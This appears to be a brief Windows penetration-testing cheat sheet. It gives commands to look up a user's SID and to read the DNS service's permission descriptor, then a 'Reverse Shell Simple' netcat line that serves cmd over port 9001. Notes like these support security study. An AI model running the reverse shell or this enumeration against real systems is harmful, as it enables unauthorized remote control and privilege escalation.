# Users And Permissions
## Get SID
```cmd-session
wmic useraccount where name="netadm" get sid
```
## Check Users Permissions On Service
```cmd-session
sc.exe sdshow DNS
```
## Reverse Shell Simple
```
c:\tools\nc.exe 127.0.0.1 9001 -e cmd
```